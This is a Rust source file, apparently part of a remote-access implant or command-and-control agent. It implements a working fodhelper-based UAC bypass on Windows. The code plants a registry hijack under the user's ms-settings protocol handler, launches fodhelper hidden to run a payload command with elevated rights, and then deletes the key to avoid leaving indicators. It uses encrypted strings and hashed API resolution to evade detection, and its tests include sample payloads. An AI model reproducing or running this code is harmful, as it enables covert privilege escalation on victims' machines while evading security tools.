// src/agent/elevation.rs
//
// UAC bypass chain (clean-room, fodhelper-based).
//
// fodhelper.exe is an auto-elevating signed Microsoft binary that reads
// the per-user registry override for the "ms-settings" protocol handler
// before it elevates. Writing our command to
// HKCU\Software\Classes\ms-settings\Shell\Open\command
// (default value + an empty DelegateExecute marker) makes fodhelper run
// that command elevated - no credentials, no DLL, no file drop.
//
// Honest failure modes (all surfaced, never hidden):
// - non-Windows: immediate "Windows only" error
// - already elevated: refused (the bypass would be a pointless no-op)
// - UAC "Always notify" policy: detected up front, bypass aborted
// - fodhelper.exe missing (pre-Windows-10): hard error
// - hijack write / trigger failure: reported with the OS error code
// - elevation OUTCOME is not verifiable from medium IL: we report that
// the chain fired and restored, and that success shows up as a new
// elevated session on the server
// The hijack key is ALWAYS removed afterwards (guard pattern), success
// or failure - a leftover ms-settings hijack breaks the victim's
// Settings app and is a loud IoC.

use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── Pure registry-path / policy logic (tested on every platform) ───────

/// HKCU-relative subkey that overrides the ms-settings protocol handler.
pub const MS_SETTINGS_COMMAND_SUBKEY: &str = r"Software\Classes\ms-settings\Shell\Open\command";

/// Registry values the chain writes under MS_SETTINGS_COMMAND_SUBKEY:
/// the default value carries the command line; DelegateExecute must exist
/// and be empty so the shell takes the command verb instead of the
/// registered COM delegate.
pub fn hijack_entries(command: &str) -> Vec<(String, String)> {
    vec![
        (String::new(), command.to_string()), // (Default)
        (aes_str!("DelegateExecute"), String::new()),
    ]
}

/// fodhelper lives in System32 on Windows 10+ (build 10240+).
pub fn fodhelper_path(system_root: &str) -> String {
    format!("{}{}", system_root, aes_str!(r"\System32\fodhelper.exe"))
}

/// UAC policy gate. ConsentPromptBehaviorAdmin = 2 (prompt for consent on
/// the secure desktop - the "Always notify" slider position) defeats
/// auto-elevation binaries: fodhelper still prompts. Every other level
/// (0 = never notify, 5 = default, ...) allows the bypass from a
/// medium-integrity admin-split token.
pub fn uac_policy_blocks_bypass(consent_prompt_behavior_admin: u32) -> bool {
    consent_prompt_behavior_admin == 2
}

/// Validate the payload command line before it is written to the
/// registry: non-empty, no control characters, bounded length. The chain
/// is a registry hijack, not a shell escape hatch.
pub fn sanitize_payload_command(command: &str) -> Result<&str, String> {
    let c = command.trim();
    if c.is_empty() {
        return Err(aes_str!("elevate:uac: empty command"));
    }
    if c.len() > 1024 {
        return Err(format!("{} ({} > 1024)", aes_str!("elevate:uac: command too long"), c.len()));
    }
    if c.chars().any(|ch| ch.is_control()) {
        return Err(aes_str!("elevate:uac: command contains control characters"));
    }
    Ok(c)
}

/// Default ConsentPromptBehaviorAdmin (Windows default UAC level). Used
/// when the value is absent OR the advapi32 exports could not be resolved
/// (the zero-path of the reg_* accessor guards): the bypass decision then
/// takes the stock-policy path, which is permissive for fodhelper.
const CPBA_DEFAULT: u32 = 5;

// ── Windows implementation ─────────────────────────────────────────────

#[cfg(target_os = "windows")]
mod win {
    use super::*;

    // HKCU / HKLM root handles and the access masks we need (winreg.h -
    // OS-fixed, not mirrored by the typed FFI config).
    const HKCU: isize = -2147483647i32 as isize; // 0x80000001
    const HKLM: isize = -2147483646i32 as isize; // 0x80000002
    const KEY_SET_VALUE: u32 = 0x0002;
    const KEY_READ: u32 = 0x20019;
    const KEY_WOW64_64KEY: u32 = 0x0100;
    const REG_SZ: u32 = 1;
    const REG_DWORD: u32 = 4;
    const ERROR_SUCCESS: i32 = 0;

    unsafe fn resolve(module: &'static [u8], name: &[u8]) -> usize {
        crate::agent::injection::win_resolve::resolve_ptr(
            module, crate::agent::injection::win_resolve::fnv1a_32(name))
    }

    type RegCreateKeyExW = unsafe extern "system" fn(isize, *const u16, u32, *const u16, u32, u32, *const u8, *mut isize, *mut u32) -> i32;
    type RegSetValueExW = unsafe extern "system" fn(isize, *const u16, u32, u32, *const u8, u32) -> i32;
    type RegOpenKeyExW = unsafe extern "system" fn(isize, *const u16, u32, u32, *mut isize) -> i32;
    type RegQueryValueExW = unsafe extern "system" fn(isize, *const u16, *const u32, *mut u32, *mut u8, *mut u32) -> i32;
    type RegDeleteTreeW = unsafe extern "system" fn(isize, *const u16) -> i32;
    type RegCloseKey = unsafe extern "system" fn(isize) -> i32;

    fn wide(s: &str) -> Vec<u16> {
        use std::os::windows::ffi::OsStrExt;
        std::ffi::OsStr::new(s).encode_wide().chain(std::iter::once(0)).collect()
    }

    // resolve_ptr returns 0 when the export (or its forwarder chain)
    // cannot be resolved - never transmute+call that (instant AV). Each
    // accessor therefore returns Option; resolve_all() pre-checks the
    // whole set and the callers map None to a graceful failure/default.
    fn reg_create() -> Option<RegCreateKeyExW> {
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| unsafe { resolve(b"advapi32.dll\0", b"RegCreateKeyExW") });
        if p == 0 { None } else { Some(unsafe { std::mem::transmute(p) }) }
    }
    fn reg_set() -> Option<RegSetValueExW> {
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| unsafe { resolve(b"advapi32.dll\0", b"RegSetValueExW") });
        if p == 0 { None } else { Some(unsafe { std::mem::transmute(p) }) }
    }
    fn reg_open() -> Option<RegOpenKeyExW> {
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| unsafe { resolve(b"advapi32.dll\0", b"RegOpenKeyExW") });
        if p == 0 { None } else { Some(unsafe { std::mem::transmute(p) }) }
    }
    fn reg_query() -> Option<RegQueryValueExW> {
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| unsafe { resolve(b"advapi32.dll\0", b"RegQueryValueExW") });
        if p == 0 { None } else { Some(unsafe { std::mem::transmute(p) }) }
    }
    fn reg_delete_tree() -> Option<RegDeleteTreeW> {
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| unsafe { resolve(b"advapi32.dll\0", b"RegDeleteTreeW") });
        if p == 0 { None } else { Some(unsafe { std::mem::transmute(p) }) }
    }
    fn reg_close() -> Option<RegCloseKey> {
        static P: std::sync::OnceLock<usize> = std::sync::OnceLock::new();
        let p = *P.get_or_init(|| unsafe { resolve(b"advapi32.dll\0", b"RegCloseKey") });
        if p == 0 { None } else { Some(unsafe { std::mem::transmute(p) }) }
    }

    /// Every advapi32 entry point the chain uses, resolved and checked
    /// once before any registry write - a null transmute would be UB.
    fn resolve_all() -> Result<(), String> {
        let ptrs = unsafe { [
            resolve(b"advapi32.dll\0", b"RegCreateKeyExW"),
            resolve(b"advapi32.dll\0", b"RegSetValueExW"),
            resolve(b"advapi32.dll\0", b"RegOpenKeyExW"),
            resolve(b"advapi32.dll\0", b"RegQueryValueExW"),
            resolve(b"advapi32.dll\0", b"RegDeleteTreeW"),
            resolve(b"advapi32.dll\0", b"RegCloseKey"),
        ] };
        if ptrs.iter().any(|p| *p == 0) {
            return Err(aes_str!("elevate:uac: failed to resolve advapi32 registry entry points"));
        }
        Ok(())
    }

    /// Read HKLM\...\Policies\System!ConsentPromptBehaviorAdmin (DWORD).
    /// Defaults to 5 (Windows default level) when the value is absent.
    fn read_consent_prompt_behavior() -> u32 {
        // None (unresolved export) degrades to the Windows default, the
        // same fallback used when the value is absent.
        let (open, query, close) = match (reg_open(), reg_query(), reg_close()) {
            (Some(o), Some(q), Some(c)) => (o, q, c),
            _ => return CPBA_DEFAULT,
        };
        unsafe {
            let subkey = wide(&aes_str!(r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"));
            let value = wide(&aes_str!("ConsentPromptBehaviorAdmin"));
            let mut hkey: isize = 0;
            if open(HKLM, subkey.as_ptr(), 0, KEY_READ | KEY_WOW64_64KEY, &mut hkey) != ERROR_SUCCESS {
                return CPBA_DEFAULT;
            }
            let mut data: u32 = CPBA_DEFAULT;
            let mut data_len = 4u32;
            let mut vtype: u32 = 0;
            let rc = query(
                hkey,
                value.as_ptr(),
                std::ptr::null(),
                &mut vtype,
                &mut data as *mut u32 as *mut u8,
                &mut data_len,
            );
            close(hkey);
            if rc == ERROR_SUCCESS && vtype == REG_DWORD { data } else { CPBA_DEFAULT }
        }
    }

    /// Write the hijack values. Returns the open key handle on success so
    /// the caller can write all values under one key.
    unsafe fn write_hijack(command: &str) -> Result<(), String> {
        let create = reg_create()
            .ok_or_else(|| aes_str!("RegCreateKeyExW unresolved"))?;
        let set = reg_set()
            .ok_or_else(|| aes_str!("RegSetValueExW unresolved"))?;
        let close = reg_close()
            .ok_or_else(|| aes_str!("RegCloseKey unresolved"))?;
        let subkey_w = wide(MS_SETTINGS_COMMAND_SUBKEY);
        let mut hkey: isize = 0;
        let mut disp: u32 = 0;
        let rc = create(
            HKCU, subkey_w.as_ptr(), 0, std::ptr::null(),
            0, KEY_SET_VALUE, std::ptr::null(), &mut hkey, &mut disp,
        );
        if rc != ERROR_SUCCESS {
            return Err(format!("{} ({})", aes_str!("RegCreateKeyExW HKCU\\...\\ms-settings failed"), rc));
        }
        for (name, data) in hijack_entries(command) {
            let name_w = wide(&name);
            let data_w = wide(&data);
            let bytes = std::slice::from_raw_parts(data_w.as_ptr() as *const u8, data_w.len() * 2);
            // The default value is addressed by a null name pointer on the
            // W APIs; an empty UTF-16 string is not equivalent.
            let name_ptr = if name.is_empty() { std::ptr::null() } else { name_w.as_ptr() };
            let rc = set(hkey, name_ptr, 0, REG_SZ, bytes.as_ptr(), bytes.len() as u32);
            if rc != ERROR_SUCCESS {
                close(hkey);
                return Err(format!("{} '{}' ({})", aes_str!("RegSetValueExW failed for"), name, rc));
            }
        }
        close(hkey);
        Ok(())
    }

    /// Remove the whole ms-settings override tree. Restores the user's
    /// original protocol handling (the stock HKCR registration is
    /// untouched - only the HKCU shadow is deleted).
    unsafe fn remove_hijack() -> Result<(), String> {
        let delete_tree = reg_delete_tree()
            .ok_or_else(|| aes_str!("RegDeleteTreeW unresolved"))?;
        let subkey_w = wide(&aes_str!(r"Software\Classes\ms-settings"));
        let rc = delete_tree(HKCU, subkey_w.as_ptr());
        match rc {
            0 | 2 => Ok(()), // 0 = deleted, 2 = never existed
            other => Err(format!("{} ({})", aes_str!("RegDeleteTreeW ms-settings failed"), other)),
        }
    }

    /// RAII guard: the hijack key is removed on every exit path, panic
    /// paths included.
    struct HijackGuard;
    impl Drop for HijackGuard {
        fn drop(&mut self) {
            unsafe { let _ = remove_hijack(); }
        }
    }

    pub fn run_fodhelper_chain(command: &str) -> Result<String, String> {
        let command = sanitize_payload_command(command)?;

        if crate::agent::lifecycle::is_elevated() {
            return Err(aes_str!("elevate:uac refused - this process is already elevated"));
        }

        let mut steps: Vec<String> = Vec::new();

        // 0. Registry FFI pre-flight (no null-pointer transmutes).
        resolve_all()?;

        // 1. UAC policy pre-flight.
        let cpba = read_consent_prompt_behavior();
        if uac_policy_blocks_bypass(cpba) {
            return Err(format!(
                "{} (ConsentPromptBehaviorAdmin={} = {})",
                aes_str!("elevate:uac blocked by UAC policy"), cpba,
                aes_str!("Always notify - fodhelper still prompts")
            ));
        }
        steps.push(format!("{} {}", aes_str!("[*] UAC level permits auto-elevation, CPBA"), cpba));

        // 2. fodhelper.exe must exist (Windows 10+).
        let system_root = std::env::var(aes_str!("SystemRoot").as_str())
            .unwrap_or_else(|_| aes_str!(r"C:\Windows"));
        let fodhelper = fodhelper_path(&system_root);
        if !std::path::Path::new(&fodhelper).is_file() {
            return Err(format!("{} {}", aes_str!("elevate:uac: fodhelper.exe not found at"), fodhelper));
        }

        // 3. Plant the hijack; the guard restores it on every exit path.
        unsafe { write_hijack(command)? };
        let _guard = HijackGuard;
        steps.push(format!("{} HKCU\\{}", aes_str!("[*] ms-settings hijack written to"), MS_SETTINGS_COMMAND_SUBKEY));

        // 4. Trigger: fodhelper elevates itself and runs our command with
        // the elevated token. Spawned hidden; we never see its output.
        let spawn = std::process::Command::new(&fodhelper)
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn();
        match spawn {
            Ok(child) => steps.push(format!("{} (pid {})", aes_str!("[+] fodhelper triggered"), child.id())),
            Err(e) => {
                return Err(format!(
                    "{}: {}\n{}",
                    aes_str!("elevate:uac: failed to start fodhelper"), e,
                    steps.join("\n")
                ));
            }
        }

        // 5. Give the auto-elevation a moment to consume the hijack before
        // the guard (drop below) removes it. 8 s covers slow hosts;
        // fodhelper reads the key during its own startup.
        std::thread::sleep(std::time::Duration::from_secs(8));
        drop(_guard);
        steps.push(aes_str!("[*] ms-settings hijack restored (key removed)"));

        // 6. Honest outcome note: from medium IL we cannot observe the
        // elevated child. Success is visible as a NEW session whose
        // integrity level is high; failure modes after the trigger
        // (AV kill of the payload, command line error) are invisible
        // to us by design.
        steps.push(aes_str!(
            "[i] chain fired; elevation outcome is not observable from medium IL - watch for a new elevated session"
        ));
        Ok(steps.join("\n"))
    }
}

#[cfg(target_os = "windows")]
pub fn run_fodhelper_chain(command: &str) -> Result<String, String> {
    win::run_fodhelper_chain(command)
}

#[cfg(not(target_os = "windows"))]
pub fn run_fodhelper_chain(_command: &str) -> Result<String, String> {
    Err(aes_str!("elevate:uac is Windows only"))
}

// ── Tests ──────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {

    // The reg_* accessors return Option now: None when resolve_ptr
    // returns 0 (unresolved advapi32 export). read_consent_prompt_behavior
    // maps None to the stock UAC default instead of transmuting address 0.
    #[test]
    fn cpba_default_is_windows_stock_value() {
        assert_eq!(CPBA_DEFAULT, 5, "stock ConsentPromptBehaviorAdmin");
        // The bypass-block table only trips on 2 (Always notify); the
        // default must stay on the permissive side so the zero-path does
        // not silently disable the chain with a bogus value.
        assert!(!uac_policy_blocks_bypass(CPBA_DEFAULT));
    }
    use super::*;

    #[test]
    fn registry_path_is_the_ms_settings_command_key() {
        assert_eq!(
            MS_SETTINGS_COMMAND_SUBKEY,
            r"Software\Classes\ms-settings\Shell\Open\command"
        );
        // HKCU-relative: the whole point of the bypass is that no admin
        // rights are needed to write it.
        assert!(!MS_SETTINGS_COMMAND_SUBKEY.starts_with("HKLM"));
    }

    #[test]
    fn hijack_entries_shape() {
        let entries = hijack_entries("C:\\tmp\\agent.exe");
        assert_eq!(entries.len(), 2);
        // First entry is the default value (empty name) carrying the command.
        assert_eq!(entries[0].0, "");
        assert_eq!(entries[0].1, "C:\\tmp\\agent.exe");
        // DelegateExecute must be present and EMPTY.
        assert_eq!(entries[1].0, "DelegateExecute");
        assert_eq!(entries[1].1, "");
    }

    #[test]
    fn hijack_entries_follow_command() {
        let a = hijack_entries("cmd.exe /c whoami");
        let b = hijack_entries("powershell.exe -ep bypass");
        assert_eq!(a[0].1, "cmd.exe /c whoami");
        assert_eq!(b[0].1, "powershell.exe -ep bypass");
    }

    #[test]
    fn fodhelper_path_layout() {
        assert_eq!(fodhelper_path("C:\\Windows"), r"C:\Windows\System32\fodhelper.exe");
        assert_eq!(fodhelper_path("D:\\WinNT"), r"D:\WinNT\System32\fodhelper.exe");
    }

    #[test]
    fn uac_policy_table() {
        // 2 = Always notify: bypass blocked.
        assert!(uac_policy_blocks_bypass(2));
        // Everything else permits auto-elevation.
        for v in [0u32, 1, 3, 4, 5] {
            assert!(!uac_policy_blocks_bypass(v), "CPBA={v}");
        }
    }

    #[test]
    fn sanitize_rejects_bad_commands() {
        assert!(sanitize_payload_command("").is_err());
        assert!(sanitize_payload_command("   ").is_err());
        assert!(sanitize_payload_command("a\nb").is_err());
        assert!(sanitize_payload_command(&"x".repeat(2000)).is_err());
        assert_eq!(sanitize_payload_command("  C:\\a.exe  ").unwrap(), "C:\\a.exe");
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn chain_is_windows_only_error_elsewhere() {
        let e = run_fodhelper_chain("cmd.exe").unwrap_err();
        assert!(e.contains("Windows only"), "got: {e}");
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn chain_validates_before_touching_registry() {
        // Empty command must fail at sanitize, before any registry write.
        let e = run_fodhelper_chain("").unwrap_err();
        assert!(e.contains("empty command"), "got: {e}");
    }
}
